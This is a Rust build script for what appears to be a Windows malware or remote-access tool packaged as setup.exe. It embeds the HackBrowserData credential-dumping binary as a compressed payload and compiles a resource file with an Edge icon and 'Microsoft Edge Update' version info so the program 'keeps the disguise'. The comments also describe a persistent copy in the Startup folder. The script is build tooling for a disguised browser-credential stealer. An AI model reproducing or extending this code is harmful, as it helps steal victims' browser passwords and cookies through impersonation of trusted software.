//! Embeds the HackBrowserData binary into the EXE so `/browser` works from a stand-alone
//! copy (the Startup copy lives alone in `%APPDATA%\...\Startup`, and the Rust binary has
//! no RCDATA resource, so the payload is included as raw bytes instead).
//!
//! Source order:
//!   1. `hbd_payload.xz` next to the sources (pre-compressed, fast path)
//!   2. `HackBrowserData/hack-browser-data.exe` (compressed on the fly with lzma-rs)
//!   3. nothing – `browser.rs` then falls back to an RCDATA resource / local file.
//!
//! Also compiles `app.rc` (Edge icon + "Microsoft Edge Update" version info) with
//! `windres` and links the result into the binary, so a renamed copy keeps the disguise.

use std::io::Cursor;
use std::path::Path;
use std::process::Command;

/// Compile `app.rc` (icon + version info) with mingw's `windres` and hand the COFF
/// resource object to the linker. A missing `windres` is not fatal: the binary still
/// builds, it just keeps the default icon.
fn build_resource(out_dir: &str) {
    let res = Path::new(out_dir).join("app.res");
    let target = match std::env::var("CARGO_CFG_TARGET_POINTER_WIDTH").as_deref() {
        Ok("64") => "pe-x86-64",
        _ => "pe-i386",
    };
    let candidates = [
        "windres",
        r"C:\msys64\ucrt64\bin\windres.exe",
        r"C:\msys64\mingw64\bin\windres.exe",
        r"C:\msys64\mingw32\bin\windres.exe",
    ];
    for tool in candidates {
        match Command::new(tool)
            .arg("app.rc")
            .arg("-O")
            .arg("coff")
            .arg("-o")
            .arg(&res)
            .arg("--target")
            .arg(target)
            .status()
        {
            Ok(s) if s.success() => {
                println!("cargo:rustc-link-arg={}", res.display());
                return;
            }
            Ok(s) => println!("cargo:warning=windres ({}) exited with {}", tool, s),
            Err(_) => {}
        }
    }
    println!("cargo:warning=windres not found; setup.exe keeps the default icon");
}

fn main() {
    println!("cargo:rerun-if-changed=hbd_payload.xz");
    println!("cargo:rerun-if-changed=HackBrowserData/hack-browser-data.exe");
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=app.rc");
    println!("cargo:rerun-if-changed=icon.ico");

    let out_dir = std::env::var("OUT_DIR").expect("OUT_DIR is set by cargo");
    build_resource(&out_dir);

    let dest = Path::new(&out_dir).join("hbd_payload.xz");

    if Path::new("hbd_payload.xz").is_file() {
        std::fs::copy("hbd_payload.xz", &dest).expect("copy hbd_payload.xz");
        return;
    }

    match std::fs::read("HackBrowserData/hack-browser-data.exe") {
        Ok(raw) => {
            let mut compressed = Vec::new();
            match lzma_rs::xz_compress(&mut Cursor::new(raw.as_slice()), &mut compressed) {
                Ok(_) => {
                    println!("cargo:warning=packs HackBrowserData into setup.exe");
                    std::fs::write(&dest, compressed).expect("write packed payload");
                }
                Err(e) => {
                    println!("cargo:warning=xz compress failed ({}); embedding raw binary", e);
                    std::fs::write(&dest, &raw).expect("write raw payload");
                }
            }
        }
        Err(e) => {
            println!(
                "cargo:warning=HackBrowserData not found ({}); /browser will need a local copy",
                e
            );
            std::fs::write(&dest, b"").expect("write empty payload");
        }
    }
}
